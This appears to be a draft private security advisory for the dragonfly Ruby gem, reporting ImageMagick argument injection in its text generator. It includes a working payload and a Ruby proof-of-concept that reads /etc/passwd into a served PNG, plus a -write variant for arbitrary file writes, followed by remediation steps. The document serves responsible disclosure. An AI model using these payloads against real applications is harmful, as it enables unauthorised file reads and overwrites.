# DF-2026-02 — ImageMagick argument injection in `text` generator label quoting (arbitrary file read/write)

> **CONFIDENTIAL — do not commit to a public branch, PR, issue or gist.** Submit through GitHub private vulnerability reporting (Security tab → “Report a vulnerability”) or e-mail the maintainer.

## Form fields (GitHub advisory)

| Field | Value |
|---|---|
| **Title** | ImageMagick argument injection in `text` generator label quoting (arbitrary file read/write) |
| **CVE ID** | *(leave blank — request via maintainer/GitHub CNA)* |
| **Ecosystem / package** | RubyGems / `dragonfly` |
| **Affected versions** | all versions through `1.4.2` (also `master` @ `a740a9d`) |
| **Patched versions** | *none at the time of writing* |
| **Severity** | Critical — `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` (9.1) |
| **CWE** | CWE-88 — Improper Neutralization of Argument Delimiters in a Command |
| **Reporter** | *[your name / handle]* |

---

## Summary

The `text` generator places the user string inside `label:"..."` and escapes only double quotes, not backslashes:

```ruby
# lib/dragonfly/image_magick/generators/text.rb
escaped_string = "\"#{string.gsub(/"/, '\"')}\""
args.push("label:#{escaped_string}")
...
Commands.generate(content, args.join(" "), format)
```

An input containing `\"` becomes `\\"` in the command. `Shellwords.shellsplit` parses `\\` as a literal backslash and the following `"` as an **unescaped closing quote**, terminating the label early. The rest of the input is parsed as separate ImageMagick argv tokens, so `-profile`, `-write`, `-set`, etc. become options.

A balanced payload that also consumes the dangling quote makes the command succeed, so the file is returned in the HTTP **200** response:

```
x\" -profile /etc/passwd -set comment \
```

## Impact

An attacker who controls the text passed to `generate(:text, ...)` can:

* **Read arbitrary files** readable by the application user. `-profile /etc/passwd` embeds the file in the served PNG's `zTXt` profile. Confirmed with `/etc/passwd` in an HTTP **200** response.
* **Write/overwrite arbitrary files** writable by the application user with `-write <path>`. Confirmed file creation before the command fails.
* Inject resource-exhaustion options (availability).

This works with the **default `verify_urls=true`** when the application uses the documented text endpoint/README pattern. No signed-URL bypass is required.

On ImageMagick builds that permit `|` or delegate execution, this argument-injection class can escalate to command execution; not demonstrated on the tested builds.

## Affected code (master `a740a9d`)

* `lib/dragonfly/image_magick/generators/text.rb:64` (`escaped_string`), `:77` (`label:`), `:86`/`:98` (`Commands.generate`)
* `lib/dragonfly/image_magick/commands.rb:25-32`
* `lib/dragonfly/shell.rb:10-22`

## Why existing fixes do not cover it

CVE-2021-33564 concerned the removed `convert` generator, not `text`. The 1.4.0 text validators cover options (`font`, colours, `format`, padding), but **not the label string**. The quote-escaping has been present for years and was never shell-safe.

## Preconditions

The application must render user-controlled text through the text generator. This is an explicitly documented pattern:

* README (Sinatra): `Dragonfly.app.generate(:text, text, "font-size" => 32).to_response(env)`
* Rails docs: `get "text/:text" => Dragonfly.app.endpoint { |params, app| app.generate(:text, params[:text], 'font-size' => 42) }`

`verify_urls` is irrelevant for the endpoint path: `RoutedEndpoint`/`JobEndpoint` apply the job directly. The attack also works through the signed server path if the app signs a job containing user text.

## Tested environment

```
Ubuntu 26.04.1 LTS (WSL2)
Ruby 3.3.8 (x86_64-linux)
Rack 3.2.9
ImageMagick 7.1.2-18 Q16
Dragonfly master a740a9d / v1.4.2
```

## Reproduction

### 1. Run the PoC

Save as `df02.rb` in the root of a Dragonfly checkout (so `lib/` resolves), then run `ruby df02.rb`.

```ruby
$LOAD_PATH.unshift File.expand_path('lib', __dir__)
require 'dragonfly'
require 'rack/mock'
require 'zlib'
require 'tmpdir'

root = Dir.mktmpdir('dfly-df02')
Dragonfly.app.configure do
  datastore :file, :root_path => File.join(root, 'store')
  url_format '/media/:job'
  verify_urls true
  secret 'production-secret'
  plugin :imagemagick
end

payload = 'x' + '\\' + '"' + ' -profile /etc/passwd -set comment ' + '\\'

endpoint = Dragonfly.app.endpoint do |params, app|
  app.generate(:text, params[:text], 'font-size' => 42)
end

env = Rack::MockRequest.env_for('/text')
env['action_dispatch.request.path_parameters'] = { text: payload }
status, headers, body = endpoint.call(env)
puts "status=#{status} content-type=#{headers['content-type']}"

png = +''
body.each { |part| png << part }
i = 8
while i < png.bytesize
  len  = png[i, 4].unpack1('N')
  type = png[i + 4, 4]
  data = png[i + 8, len]
  if type == 'zTXt'
    nul = data.index("\x00")
    dec = Zlib::Inflate.inflate(data[nul + 2..-1])
    raw = [dec.gsub(/\s+/, '')].pack('H*') rescue ''
    puts raw.lines.grep(/root:/).first(1)
  end
  i += 12 + len
end
```

### 2. Expected vs observed

| Test | Expected secure behaviour | Observed |
|---|---|---|
| Documented endpoint with payload | Text rendered; no options | **200**, `content-type: image/png`, `/etc/passwd` in `zTXt` profile |
| Server URL, `verify_urls=false`, `-write /tmp/x` | Rejected | **500** after the command fails, but `/tmp/x` is written first |
| Signed URL (`verify_urls=true`) with user text | Only the requested text image | **500**/file write; with the `-set comment` payload, 200 + file read |

Observed output:

```
status=200 content-type=image/png
root:x:0:0:root:/root:/bin/bash
```

The payload is valid for either documented pattern:

* Sinatra/README: `Dragonfly.app.generate(:text, text, ...).to_response(env)`
* Rails: `Dragonfly.app.endpoint { |params, app| app.generate(:text, params[:text], ...) }`

### 3. File write variant

```ruby
payload = 'x' + '\\' + '"' + ' -write /tmp/dfly-text-write.png \\"'
```

The injected `-write` creates the file before the command eventually fails on the remaining token. The endpoint returns 500, but the write side effect is confirmed.

## Remediation

1. **Primary:** prefer argv arrays over shell strings (`Open3.capture3(*argv)`), so the label is a single argument and never re-parsed.
2. If the string builder remains, escape backslashes **before** quotes:
   `string.gsub(/\\/){'\\\\'}.gsub(/"/){'\"'}` — and still treat the text as untrusted.
3. Do not place user text inside a shell-parsed command at all; write the text to a temp file and use `label:@file` with a restricted `@` policy, or pass the label as an argv element.
4. Add regression tests for `\"`, trailing backslashes, newlines and unbalanced quotes.

Minimal band-aid:

```ruby
escaped_string = '"' + string.gsub(/\\/, '\\\\\\\\').gsub(/"/, '\\"') + '"'
```
